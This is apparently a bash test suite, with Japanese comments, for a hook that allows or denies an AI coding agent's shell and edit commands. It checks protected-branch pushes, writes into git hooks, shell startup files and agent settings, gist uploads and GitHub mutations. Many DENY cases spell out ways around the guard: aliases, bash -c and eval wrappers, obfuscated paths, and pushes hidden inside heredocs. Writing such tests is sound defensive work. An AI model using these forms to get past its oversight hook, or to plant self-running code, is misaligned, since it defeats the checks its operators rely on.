t ALLOW "cat <<'A' > a.md && cat <<'B' > b.md"$'\n'"${_DOC}A"$'\n'"${_DOC}B"
# 本文の終わりは bash と同じに読む（終わりの印でない行の後ろの本文も data として読む）
t ALLOW "cat > f.md <<'EOF'"$'\n'" EOF"$'\n'"EOF "$'\n'"'EOF'"$'\n'"git push -u origin <作業 Branch>"$'\n'"EOF"
t ALLOW "cat > f.md <<-'EOF'"$'\n\t'"git push -u origin <作業 Branch>"$'\n\t'"EOF"
# 終わりの印が無い本文は外さない（前と同じく本文の行を調べる）
t DENY  "cat > f.md <<'EOF'"$'\n'"git push -u origin <作業 Branch>"
t DENY  "cat > f.md <<'EOF'"$'\n'"git push -u origin <作業 Branch>"$'\n'"EOF "
t DENY  "cat > f.md <<-'EOF'"$'\n'"git push -u origin <作業 Branch>"$'\n'"  EOF"
# 引用しない印で本文に置き換え（逆引用符・$）があるときは、 bash が本文の中を流すので、 前と同じく本文を調べる
t DENY  "cat > notes.md <<EOF"$'\n'"${_DOC}EOF"
# 本文の外の命令は今までどおり読む。 閉じる語の紛らわしい形でも、 本文の外の push を本文と読み違えない
t DENY  "cat > f.md <<'EOF'"$'\n'"${_DOC}EOF"$'\n'"git push origin main 2>&1 | tail -2"
t DENY  "cat > f.md <<'EOF' && git push origin main"$'\n'"${_DOC}EOF"
t DENY  "cat > f.md <<'EOF'; git push --force origin feature/1-x"$'\n'"${_DOC}EOF"
t DENY  "cat > f.md <<-'EOF'"$'\n'"x"$'\n\t'"EOF"$'\n'"git push origin main"
t DENY  "cat > f.md <<'EOF'"$'\n'" EOF"$'\n'"EOF"$'\n'"git push origin main"$'\n'"EOF"
t DENY  "cat > f.md <<\"EOF\""$'\n'"x"$'\n'"EOF"$'\n'"git push origin main"
t DENY  "cat > f.md <<\\EOF"$'\n'"x"$'\n'"EOF"$'\n'"git push -d origin main"
t DENY  "cat > f.md <<E\"O\"F"$'\n'"x"$'\n'"EOF"$'\n'"git push origin main"
t DENY  "cat > f.md <<'A' <<'B'"$'\n'"x"$'\n'"A"$'\n'"y"$'\n'"B"$'\n'"git push origin main"
# 同じ文に git などの命令があるときは、 前と同じく本文の行も命令として調べる
t DENY  "cat > f.md <<'EOF'"$'\n'"${_DOC}EOF"$'\n'"git push -u origin feature/1-x 2>&1 | tail -2"
t DENY  "cat > f.md <<'EOF'"$'\n'"git push origin main"$'\n'"EOF"$'\n'"git add f.md"
# 書いた本文を同じ文の中で流しうる形と、 後で流れうる道へ書く形も、 前と同じく本文の行を命令として調べる
_SH=$'git push origin main\n'
t DENY  "cat <<'EOF' |"$'\n'"${_SH}EOF"$'\n'"bash"
t DENY  "cat > s.sh <<'EOF'"$'\n'"${_SH}EOF"$'\n'"bash s.sh"
t DENY  "cat > s.sh <<'EOF'"$'\n'"${_SH}EOF"$'\n'"chmod +x s.sh && ./s.sh"
t DENY  "cat > s.sh <<'EOF'"$'\n'"${_SH}EOF"$'\n'"bash -c 'bash s.sh'"
t DENY  "cat > Makefile <<'EOF'"$'\n'"all:"$'\n\t'"${_SH}EOF"$'\n'"make"
t DENY  "cat > s.py <<'EOF' && python3 s.py"$'\n'"${_SH}EOF"
t DENY  "cat > .git/hooks/pre-commit <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat <<'EOF' | tee .githooks/pre-push"$'\n'"${_SH}EOF"
t DENY  "cat > .claude/settings.local.json <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat >> ~/.bashrc <<'EOF'"$'\n'"${_SH}EOF"
# 道の大文字と小文字の違い・glob の字・展開・ほかの自動で流れる置き場でも、 同じく本文の行を調べる
t DENY  "cat > .GIT/HOOKS/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .gi?/hoo?s/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cd .gi[t]/hoo[k]s && cat > pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .gi*/ho*/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  'cat >> $HOME/.bashrc <<'"'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .husky/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .envrc <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat >> ~/.bash_aliases <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .mcp.json <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat >> ~/.bash_logout <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > ~/.claude.json <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > scripts/githooks/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "CDPATH=.husky cd _ && cat > ../pre-push <<'EOF'"$'\n'"${_SH}EOF"
_ESC=$'cat > $\'\\x2ehusky/pre-push\' <<\'EOF\'\n'
t DENY  "${_ESC}${_SH}EOF"
# 名前に hooks・envrc などを含むだけの文書は、 後で流れうる道でないので外す
t ALLOW "cat > docs/webhooks.md <<'EOF'"$'\n'"${_DOC}EOF"
t ALLOW "cat > docs/envrc_notes.md <<'EOF'"$'\n'"${_DOC}EOF"
# 書き先が文書の拡張子の素の道でないときは、 置き場の名前の書き方によらず、 本文の行を調べる
t DENY  "cat > s.sh <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .husky./pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .envrc. <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > \".husky \"/pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "CDPATH=x:.husky cd _ && cat > ../pre-push <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > notes.md. <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat <<'EOF' | tee notes.md s.sh"$'\n'"${_SH}EOF"
t DENY  "cat <<'EOF' >&out"$'\n'"${_SH}EOF"
t DENY  "cat > out.txt <<'EOF'"$'\n'"${_SH}EOF"
t DENY  "cat > .github/workflows/x.yml <<'EOF'"$'\n'"${_SH}EOF"
t ALLOW "cat > docs/NOTES.MD <<'EOF'"$'\n'"${_DOC}EOF"
t ALLOW "cat <<'EOF' > out.log 2>&1"$'\n'"${_DOC}EOF"
t ALLOW "cat <<'EOF' | tee -a docs/log.md | head -3"$'\n'"${_DOC}EOF"
t ALLOW "cat <<'EOF'"$'\n'"${_DOC}EOF"
# gh api は、 REST は旗（-X・--method・-f・-F・--field・--raw-field・--input）で、 graphql は query の中の
# mutation の語で書き込みと見る（段 4 の決めること 13-a。 道や --jq の中の mutation の綴りでは止めない。 前の
# #420 の照らし〔GraphQL の呼び出しと引数を読みきれない形の mutation の語を止める〕を替えた）
t ALLOW "gh api repos/o/r/contents/docs/mutation_notes.md --jq .content"
t ALLOW "gh api repos/{owner}/{repo}/contents/docs/mutation.md --jq .content 2>&1 | head -3"
t ALLOW "gh api graphql --jq .data.mutation"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: graphql の query が無い（--jq の mutation は出力の絞り込み）
t ALLOW "gh api GraphQL --jq .mutation"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: graphql の query が無い（--jq の mutation は出力の絞り込み）
t ALLOW "gh api https://api.github.com/graphql --jq .mutation"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: graphql の query が無い（--jq の mutation は出力の絞り込み）
t DENY  "gh api graphql -f query='mutation { x }'"
t DENY  "gh api 'graphql?query=mutation{x}'"
t ALLOW 'gh api "$EP" --jq .mutation'   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: 単純な命令の引用した道は旗で見る（--jq の mutation は出力の絞り込み。 管などの読めない形の中では、 頭が展開の語は旗になりうるので止める）
t ALLOW "gh api repos/o/r/contents/mutation%2Emd"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: REST の読み出し（道の中の mutation の綴り）
t ALLOW "gh api gr{a,}phql --jq .mutation"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: {a,b} で割れても、 頭が字の語は旗にならず、 query の無い読み出し
t ALLOW "gh api repos/o/r/contents/mutation*.md"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: REST の読み出し（道の中の mutation の綴り）
t ALLOW "gh api repos/o/r/contents/mutation?.md"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: REST の読み出し（道の中の mutation の綴り）
t ALLOW "gh api repos/o/r/contents/mutation[1].md"   # 段 4 の作り直し（#597）で ALLOW: ④ 13-a: REST の読み出し（道の中の mutation の綴り）
t DENY  "gh api repos/o/r/contents/mutation.md -X DELETE"

echo "== 判断できないときは拒否する（壊れた python3・古い bash・内部の失敗） =="
# 環境を変えて流す。 古い bash の実機は CI に無いので、 版を低く装う環境変数で確かめる
# （bash 4.3 の実機では、 直す前の hook で、 引数の無い `git push` の 3 件が落ちた。 2026-10-22）。
run_hook_env() {
  local envs="$1" cmd="$2" cwd="$3" tool="$4" payload
  payload="$(python3 -c '
import json,sys
t,c=sys.argv[1],sys.argv[2]
key={"NotebookEdit":"notebook_path"}.get(t, "file_path" if t in ("Edit","Write","MultiEdit") else "command")
print(json.dumps({"tool_name":t,"tool_input":{key:c}}))' "$tool" "$cmd")"
  ( cd "$cwd" && printf '%s' "$payload" | env CLAUDE_PROJECT_DIR= "$envs" bash "$HOOK" >/dev/null 2>&1 )
  [ $? -eq 2 ] && echo DENY || echo ALLOW
}
te() {
  _mine || return 0
  local exp="$1" envs="$2" cmd="$3" cwd="${4:-$WORK/on_feature}" tool="${5:-Bash}"
  local got; got="$(run_hook_env "$envs" "$cmd" "$cwd" "$tool")"
  if [ "$got" = "$exp" ]; then PASS=$((PASS+1));
  else FAIL=$((FAIL+1)); _ng '  NG  期待=%-5s 実際=%-5s  [%s] %s\n' "$exp" "$got" \
         "$(_m "$envs" | sed -E 's#^PATH=[^:]*/(py_[a-z0-9]+):.*#PATH=<\1>:...#')" "$(_m "$cmd")"; fi
}
REAL_PY="$(command -v python3)"
mkdir -p "$WORK/py_fail" "$WORK/py_silent" "$WORK/py_seg" "$WORK/py_seg0" "$WORK/py_xutf"
printf '#!/bin/sh\nexit 1\n' > "$WORK/py_fail/python3"                    # 落ちる
printf '#!/bin/sh\nexit 0\n' > "$WORK/py_silent/python3"                  # 何も出さない
# 主の script（guard_main.py）の呼び出しは、 引数に「-」（判定する入力を標準入力から読む印）があることで見分ける
# （前のガードの 2 回目の呼び出しと同じ印。 ほかの python3 の呼び出し〔試験の入力を作る物〕は本物に渡す）
printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = "-" ] && exit 1; done\nexec "%s" "$@"\n' "$REAL_PY" > "$WORK/py_seg/python3"   # 主の呼び出しだけ落ちる
printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = "-" ] && exit 0; done\nexec "%s" "$@"\n' "$REAL_PY" > "$WORK/py_seg0/python3"  # 主の呼び出しだけ何も出さない
# 入出力を UTF-8 にそろえる指定（-X utf8）が無ければ落ちる。 この機械の文字コードは UTF-8 なので、
# 指定が無くても本物の python3 では判定が変わらず、 指定を外したことに気づけないため
printf '#!/bin/sh\np=\nfor a in "$@"; do [ "$p" = "-X" ] && [ "$a" = "utf8" ] && exec "%s" "$@"; p="$a"; done\nexit 1\n' "$REAL_PY" > "$WORK/py_xutf/python3"
chmod +x "$WORK/py_fail/python3" "$WORK/py_silent/python3" "$WORK/py_seg/python3" "$WORK/py_seg0/python3" "$WORK/py_xutf/python3"
te DENY  "PATH=$WORK/py_fail:$PATH"            "git push origin main"
te DENY  "PATH=$WORK/py_fail:$PATH"            "git status"
te DENY  "PATH=$WORK/py_silent:$PATH"          "git status"
te DENY  "PATH=$WORK/py_silent:$PATH"          "src/pdm/cli/test.py" "$WORK/on_feature" Edit
te DENY  "PATH=$WORK/py_seg:$PATH"             "git push origin main"
te DENY  "PATH=$WORK/py_seg0:$PATH"            "git push origin main"
# ふだんは通る命令でも拒否する（偽の python3 が効かなくなったら、 ここで気づく）
te DENY  "PATH=$WORK/py_seg:$PATH"             "git status"
te DENY  "PATH=$WORK/py_seg0:$PATH"            "git status"
te ALLOW "PATH=$WORK/py_xutf:$PATH"            "git status"
te DENY  "MIRUME_GUARD_ASSUME_BASH=4.3"        "git status"
te DENY  "MIRUME_GUARD_ASSUME_BASH=3.2"        "git status"
te ALLOW "MIRUME_GUARD_ASSUME_BASH=9.9"        "git status"
te DENY  "MIRUME_GUARD_TEST_INTERNAL_ERROR=1"  "git status"
# 入出力の文字コードが UTF-8 でない環境（Windows の日本語の環境の cp932 など）でも、 同じ判定にする
te ALLOW "PYTHONIOENCODING=cp932"              "echo 'a — b'"
te DENY  "PYTHONIOENCODING=cp932"              "echo 'a — b'; git push origin main"
# 作業の場所や PYTHONPATH に、 標準と同じ名前の module（ここでは読むと落ちる json.py と shlex.py。
# 1 回目と 2 回目の python3 がそれぞれ読む）があっても、 それを読まずに同じ判定にする
# （読むと、 判断できずにすべてを拒否してしまう）
setup_repo "$WORK/on_feature_mod" feature/1-x
mkdir -p "$WORK/mods"
for m in json shlex; do
  printf 'raise ImportError("x")\n' > "$WORK/on_feature_mod/$m.py"
  printf 'raise ImportError("x")\n' > "$WORK/mods/$m.py"
done
t ALLOW "git status"                           "$WORK/on_feature_mod"
t DENY  "git push origin main"                 "$WORK/on_feature_mod"
te ALLOW "PYTHONPATH=$WORK/mods"               "git status"
te DENY  "PYTHONPATH=$WORK/mods"               "git push origin main"
# 直す前は、 決まった印で始まる Bash の命令を別の種類の入力として素通りさせていた（印の確かめで塞いだ）
t DENY  "@@FILE@@x; git push origin main"
t DENY  $'@@FILE@@x\ngit push origin main'
t DENY  "@@FILE@@x; git push --force origin feature/1-x"

echo "== 書き方によらず、 守る Branch を見分ける（#472） =="
# 試しの家（HOME を替えて流す）の下の Repository と、 家の設定の別名
setup_repo "$WORK/home/r_main" main
setup_repo "$WORK/home/r_feat" feature/9-h
git config --file "$WORK/home/.gitconfig" alias.gci commit
H="HOME=$WORK/home"
te DENY  "$H" 'git -C ~/r_main commit -m x'
te DENY  "$H" 'cd ~/r_main && git commit -m x'
te DENY  "$H" 'cd ~ && cd r_main && git commit -m x'
te DENY  "$H" 'git -C $HOME/r_main commit -m x'
te DENY  "$H" 'cd "$HOME/r_main" && git commit -m x'
te DENY  "$H" 'cd ~ && git -C r_main commit -m x'
te DENY  "$H" 'cd && cd r_main && git commit -m x'
te ALLOW "$H" 'git -C ~/r_feat commit -m x'                          "$WORK/home/r_main"
te ALLOW "$H" 'cd ~/r_feat && git commit -m x'                       "$WORK/home/r_main"
te ALLOW "$H" 'cd ~ && cd r_feat && git commit -m x'                 "$WORK/home/r_main"
te ALLOW "$H" 'git -C ~/r_main status'
te ALLOW "$H" 'cd ~/r_main && git log -1'
te DENY  "$H" 'git gci -m x'                                         "$WORK/on_main"
te ALLOW "$H" 'git gci -m x'                                         "$WORK/on_feature"
# 場所の読み方（その 1）
t DENY  "cd $WORK && cd on_main && git commit -m x"
t ALLOW "cd $WORK && cd on_feature && git commit -m x"              "$WORK/on_main"
t DENY  "cd $WORK/on_feature && cd ../on_main && git commit -m x"
t ALLOW "cd $WORK/on_main && cd ../on_feature && git commit -m x"   "$WORK/on_main"
t DENY  "cd $WORK && git -C on_main commit -m x"
t ALLOW "cd $WORK && git -C on_feature commit -m x"                 "$WORK/on_main"
t DENY  "git -C $WORK -C on_main commit -m x"
t DENY  "cd -P $WORK/on_main && git commit -m x"
t DENY  "cd $WORK/on_main && cd $WORK/on_feature && cd - && git commit -m x"
t ALLOW "cd $WORK/on_feature && cd $WORK/on_main && cd - && git commit -m x" "$WORK/on_main"
# 別名の読み方（その 1）
git -C "$WORK/on_main" config alias.ci commit
git -C "$WORK/on_main" config alias.c2 ci
git -C "$WORK/on_main" config alias.sh1 '!git commit -m x'
git -C "$WORK/on_main" config alias.status commit                   # 組み込みを隠す別名は git が使わない
git -C "$WORK/on_feature" config alias.ci commit
git -C "$WORK/on_feature" config alias.p push
t DENY  "git ci -m x"                                                "$WORK/on_main"
t DENY  "git c2 -m x"                                                "$WORK/on_main"
t DENY  "git sh1"                                                    "$WORK/on_main"
t ALLOW "git status"                                                 "$WORK/on_main"
t ALLOW "git ci -m x"                                                "$WORK/on_feature"
t DENY  "git p origin main"                                          "$WORK/on_feature"
t ALLOW "git p origin feature/1-x"                                   "$WORK/on_feature"
t DENY  "git -c alias.zz=commit zz -m x"                             "$WORK/on_main"
t DENY  "git -c alias.ZZ=commit zz -m x"                             "$WORK/on_main"
t ALLOW "git -c alias.zz=commit zz -m x"                             "$WORK/on_feature"
t DENY  "git --config-env=alias.zz=V zz -m x"                        "$WORK/on_main"
t ALLOW "git frobnicate"                                             "$WORK/on_main"
# 場所の読み方（その 2）
mkdir -p "$WORK/on_main/sa" "$WORK/on_main/sb"
t DENY  "(cd sa) && (cd sb) && git commit -m x"                      "$WORK/on_main"
t DENY  "cd sa | cat; git commit -m x"                               "$WORK/on_main"
t DENY  "(cd on_feature) && cd on_main && git commit -m x"           "$WORK"
t DENY  "cd nowhere 2>/dev/null; cd on_main && git commit -m x"      "$WORK"
t DENY  "echo \"x; cd $WORK/on_feature\" ; git commit -m x"          "$WORK/on_main"
t DENY  'cd $OLDPWD && git commit -m x'                              "$WORK/on_feature"
t DENY  'cd - && git commit -m x'                                    "$WORK/on_feature"
t DENY  'cd "$X" && git commit -m x'                                 "$WORK/on_feature"
t DENY  'cd "$X" && git branch -m newname'                           "$WORK/on_feature"
t DENY  'cd "$X" && git branch -m feature/9-renamed'                 "$WORK/on_feature"
t ALLOW 'cd "$X" && git status'                                      "$WORK/on_feature"
t ALLOW 'cd "$X" && git log -1'                                      "$WORK/on_feature"
t ALLOW 'cd "$X" && git branch'                                      "$WORK/on_feature"
t ALLOW 'cd "$X" && git push origin feature/1-x'                     "$WORK/on_feature"
te DENY  "$H" 'cd ${HOME}/r_main && git commit -m x'
te ALLOW "$H" 'cd ${HOME}/r_feat && git commit -m x'                 "$WORK/home/r_main"
te ALLOW "$H" 'git -C $HOME/r_feat commit -m x'                      "$WORK/home/r_main"
te DENY  "$H" 'git -C ~nobody/x commit -m x'
te DENY  "$H" 'cd ~/r_main && cd ../r_feat | cat; git commit -m x'
# 場所の読み方（その 3）
mkdir -p "$WORK/lit/~" "$WORK/lit/\$HOME"
setup_repo "$WORK/lit/~/r" main
setup_repo "$WORK/lit/\$HOME/r" main
te DENY  "$H" "cd '~/r' && git commit -m x"                          "$WORK/lit"
te DENY  "$H" "cd '\$HOME/r' && git commit -m x"                     "$WORK/lit"
te DENY  "$H" "git -C '~/r' commit -m x"                             "$WORK/lit"
# 区切りの読み方
t DENY  "cd $WORK/on_main; @@EXTRA@@; git commit -m x"
t DENY  "cd $WORK/on_main; /x/@@EXTRA@@ ; git commit -m x"
t DENY  '@@EXTRA@@; cd "$X" && git commit -m x'
# 別名の読み方（その 2）
t DENY  "git --git-dir=$WORK/on_main/.git ci -m x"                   "$WORK/on_feature"
t DENY  "git --git-dir=$WORK/on_main/.git zz"                        "$WORK/on_feature"
t ALLOW "git --git-dir=$WORK/on_main/.git status"                    "$WORK/on_feature"
# 別名の読み方（その 3）
git config --file "$WORK/home/.gitconfig" alias.gp push
git -C "$WORK/on_feature" config alias.l1 l2
git -C "$WORK/on_feature" config alias.l2 l1
t DENY  "git -c alias.zz=status -c alias.zz=commit zz -m x"          "$WORK/on_main"
t DENY  "git -c alias.zz=commit ZZ -m x"                             "$WORK/on_main"
t DENY  "git -c 'alias.zz=-p commit' zz -m x"                        "$WORK/on_feature"
te DENY  "$H" "git -C $WORK/nowhere gp origin main"                  "$WORK/on_feature"
t DENY  "git l1"                                                     "$WORK/on_feature"
# 場所の読み方（その 4）
t DENY  "pushd $WORK/on_main && git commit -m x"
t DENY  "pushd $WORK/on_main >/dev/null; git commit -m x"
t ALLOW "pushd $WORK/on_main >/dev/null; popd >/dev/null; git commit -m x"
t DENY  "pushd +1 && git commit -m x"
t DENY  "popd && git commit -m x"
t ALLOW "pushd $WORK/on_main && git status"
# 包みの読み方
t DENY  "bash -c 'echo hi'; git push origin main"
t DENY  "timeout 5 bash -c 'true' && git commit -m x"                "$WORK/on_main"
t DENY  "sh -c 'true' x; git tag v9.9.9"
t DENY  "bash -c true; gh api -X POST repos/x/y/issues"
t DENY  "eval 'echo hi'; git push origin main"
t DENY  "eval git push origin main"
t DENY  "$(printf "bash -c 'true'\ngit push origin main")"
t DENY  "$(printf "bash -c 'git push origin main'\necho hi")"
t DENY  "bash -c 'echo hi'; git push origin feature/1-x"   # 読めない形の中の書き込み（#472 の 2-A）
t ALLOW "eval 'echo hi'; git status"
# GitHub の上の設定の変更（その 1）
t DENY  "gh repo deploy-key add k.pub"
t DENY  "gh repo deploy-key delete 1"
t ALLOW "gh repo deploy-key list"
t DENY  "gh repo autolink create X- https://example.invalid/<num>"
t DENY  "gh repo autolink delete 1"
t ALLOW "gh repo autolink list"
t DENY  "gh repo unarchive MirumeAI/x"
# gist への書き出し（作業 Branch の上でも止め、 読む形だけ通す。 #481 の利用者の決定 481-3-a）
t DENY  "gh gist create notes.txt --public"
t DENY  "gh gist create notes.txt"
t DENY  "gh gist new notes.txt"
t DENY  "gh gist edit abc notes.txt"
t DENY  "gh gist delete abc"
t DENY  "gh gist rename abc a.txt b.txt"
t DENY  "gh gist clone abc"
t DENY  "gh gist --public create notes.txt"
t DENY  "gh gist create notes.txt --public"                                "$WORK/on_main"
t DENY  "bash -c 'gh gist create notes.txt --public'"                       # 読めない形の中の書き込み
t DENY  "gh gist \"\$SUB\" notes.txt"                                        # 命令の語を読めない
t ALLOW "gh gist list"
t ALLOW "gh gist ls --limit 5"
t ALLOW "gh gist view abc"
t ALLOW "gh gist view abc --raw --filename a.txt"
t ALLOW "gh gist --help"

# 読めない形の中の書き込み（#472 の 2-A）
t DENY  "bash -c \"\$(printf 'git commit -m x')\""                      "$WORK/on_feature"
t DENY  "bash -c \"\`echo git\` commit -m x\""                         "$WORK/on_feature"
t DENY  "bash -c \"\$((1)); git commit -m x\""                         "$WORK/on_feature"
t DENY  "bash -c \"\${X:-git} commit -m x\""                           "$WORK/on_feature"
t DENY  "cd $WORK/on_main"$'\n'"bash -c 'true'"$'\n'"git commit -m x"
t DENY  "cd $WORK/on_main"$'\n'"echo 'sh -c x'"$'\n'"git commit -m x"
t DENY  "cd $WORK/on_main && bash -c 'git commit -m x'"
t DENY  "cd $WORK/on_main && bash -c true && git push"
t DENY  "pushd $WORK/on_main && bash -c true; git commit -m x"
t DENY  "cd $WORK/on_main && (cd $WORK/on_feature) && git commit -m x"
t DENY  "cd $WORK/on_main; x=\$(cd $WORK/on_feature); git commit -m x"
t DENY  "cd $WORK/on_main && { cd $WORK/on_feature; } | cat; git commit -m x"
t DENY  "bash -e -c 'git commit -m x'"                                   "$WORK/on_feature"
t DENY  "bash -euo pipefail -c 'git push origin main'"                   "$WORK/on_feature"
t DENY  "bash --norc -c 'git commit -m x'"                               "$WORK/on_feature"
t DENY  "bash -O extglob -c 'git commit -m x'"                           "$WORK/on_feature"
t DENY  "\$GIT commit -m x"                                              "$WORK/on_feature"
t DENY  "find . -maxdepth 0 -exec git commit -m x \\;"                   "$WORK/on_feature"
t DENY  "gh api -X POST repos/x/y/issues | cat"
t DENY  "x=\$(true) && git -C $WORK/on_feature commit -m x"              "$WORK/on_main"
t ALLOW "git log --oneline -1 | head -3"                                 "$WORK/on_main"
t ALLOW "x=\$(git rev-parse HEAD) && echo \$x"                           "$WORK/on_main"
t ALLOW "bash -c 'git status'"                                           "$WORK/on_main"
t ALLOW "gh api repos/x/y --jq .sha | head -1"
t ALLOW "cd $WORK/on_feature && git fetch -q origin +refs/heads/main:refs/remotes/origin/main && [ \"\$(git rev-parse HEAD)\" = x ] && [ \"\$(gh api repos/x/y/commits/main --jq .sha)\" = y ] && gh pr ready 1 && gh pr merge 1 --squash --match-head-commit abc"   "$WORK/on_main"
t DENY  "git commit -m \$'a'"                                            "$WORK/on_feature"
t DENY  "git commit -m x &"                                              "$WORK/on_feature"
t DENY  "if true; then cd $WORK/on_main; fi; git commit -m x"            "$WORK/on_feature"
t DENY  "x=\$(git commit -m x)"                                          "$WORK/on_feature"
t DENY  $'bash <<\'EOF\'\ngit commit -m x\nEOF'                          "$WORK/on_feature"
t DENY  "cat <<EOF"$'\n'"\$(git commit -m x)"$'\n'"EOF"                  "$WORK/on_feature"
t DENY  "git ci -m x | cat"                                              "$WORK/on_feature"
t ALLOW "git -c alias.zz=status zz | cat"                                "$WORK/on_main"
t DENY  "find . -maxdepth 0 -exec gh api --method POST x \\;"
t DENY  "find . -maxdepth 0 -exec gh pr merge 1 --admin \\;"
t ALLOW "cd $WORK/nope && git commit -m x"                               "$WORK/on_main"
# 移った先の読み方（条件の後の移動・場所を読めない移動）
t DENY  "cd $WORK/on_main; test -d $WORK/nope && cd $WORK/on_feature; git commit -m x"
t DENY  "[ -d $WORK/on_feature ] && cd $WORK/on_feature; git commit -m x"   "$WORK/on_main"
t ALLOW "test -d $WORK/on_feature && cd $WORK/on_feature && git commit -m x"   "$WORK/on_main"
t ALLOW "cd $WORK/nope; git commit -m x"                                 "$WORK/on_feature"
t DENY  "cd $WORK/nope; git commit -m x"                                 "$WORK/on_main"
# commit・gh の文を heredoc で渡すふだんの形
t ALLOW "cd $WORK/on_feature && git commit -m \"\$(cat <<'EOF'"$'\n'"直し (x) | y"$'\n'"EOF"$'\n'")\""   "$WORK/on_main"
t DENY  "cd $WORK/on_main && git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")\""         "$WORK/on_feature"
t ALLOW "git commit -q -F - <<'EOF' && git push -q origin feature/1-x"$'\n'"直し (x) | y; z"$'\n'"EOF"
t DENY  "git commit -q -F - <<'EOF' && git push -q origin feature/1-x"$'\n'"直し"$'\n'"EOF"   "$WORK/on_main"
t ALLOW "gh pr create --title t --body \"\$(cat <<'EOF'"$'\n'"本文 \$(x)"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -q -F - <<EOF"$'\n'"\$(git push origin main)"$'\n'"EOF"   "$WORK/on_feature"
# 別の Repository を指す前置きと旗・組み込みの一覧を取れない git
git -C "$WORK/on_main" config alias.st commit
git -C "$WORK/on_feature" config alias.st status
t DENY  "git --git-dir=$WORK/on_main/.git st"                            "$WORK/on_feature"
t DENY  "GIT_DIR=$WORK/on_main/.git git commit -m x"                     "$WORK/on_feature"
t ALLOW "GIT_DIR=$WORK/on_main/.git git status"                          "$WORK/on_feature"
mkdir -p "$WORK/oldgit"
printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = "--list-cmds=builtins" ] && exit 1; done\nexec "%s" "$@"\n' "$(command -v git)" > "$WORK/oldgit/git"
chmod +x "$WORK/oldgit/git"
te DENY  "PATH=$WORK/oldgit:$PATH" "git status"                          "$WORK/on_main"
te DENY  "PATH=$WORK/oldgit:$PATH" "git --git-dir=$WORK/on_feature/.git status"   "$WORK/on_feature"
te ALLOW "PATH=$WORK/oldgit:$PATH" "git status"                          "$WORK/on_feature"
# 組み込みの一覧を取れない git では、 別名を解く前の子命令でも調べる
setup_repo "$WORK/al_main" main
git -C "$WORK/al_main" config alias.commit log
git -C "$WORK/al_main" config alias.push status
te DENY  "PATH=$WORK/oldgit:$PATH" "git -c alias.commit=status commit -m x"   "$WORK/on_main"
te DENY  "PATH=$WORK/oldgit:$PATH" "git -c alias.push=status push origin main"
te DENY  "PATH=$WORK/oldgit:$PATH" "git commit -m x"                     "$WORK/al_main"
te DENY  "PATH=$WORK/oldgit:$PATH" "git push"                            "$WORK/al_main"
t DENY  "git commit -m x"                                                "$WORK/al_main"
te ALLOW "PATH=$WORK/oldgit:$PATH" "git -c alias.zz=commit zz -m x"
# 文を heredoc で渡す形の本文は、 bash が heredoc と読む所だけを data として読む
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'"bash -x -c 'cd $WORK/on_main && git commit -m y'"$'\n'"EOF"$'\n'")\""
t ALLOW "git commit -m \"\$(cat <<-'EOF'"$'\n\t'"直し"$'\n\t'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<-'EOF'"$'\n\t'"直し"$'\n\t'"EOF"$'\n'")\""   "$WORK/on_main"
t DENY  "git commit -q -F - # <<'EOF'"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"
t DENY  "git commit -q -F - \"<<'EOF'\""$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"
t DENY  "git commit -q -F - ; bash <<'EOF'"$'\n'"bash -x -c 'git push origin main'"$'\n'"EOF"
t DENY  "gh pr comment 1 --body-file - ; bash <<'EOF'"$'\n'"bash -x -c 'git push origin main'"$'\n'"EOF"
t ALLOW "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"EOF"
t ALLOW "git commit --file - <<'EOF'"$'\n'"直し"$'\n'"EOF"
t ALLOW "git commit --file=- <<'EOF'"$'\n'"直し"$'\n'"EOF"
t DENY  "git commit -F - <<'EOF'"$'\n'"直し"$'\n'"EOF"                    "$WORK/on_main"
t DENY  "git commit -F - <<EOF"$'\n'"直し"$'\n'"EOF"$'\n'"git commit -m x"  "$WORK/on_main"
t ALLOW "gh issue create -t t -F - <<'EOF'"$'\n'"本文"$'\n'"EOF"
t DENY  "gh issue create -t t -F - <<'EOF'"$'\n'"本文"$'\n'"EOF"$'\n'"cd $WORK/nope"$'\n'"git commit -m x"   "$WORK/on_main"
t DENY  "gh issue create -t t -F - <<'EOF' && cd $WORK/nope"$'\n'"本文"$'\n'"EOF"$'\n'"git commit -m x"   "$WORK/on_main"
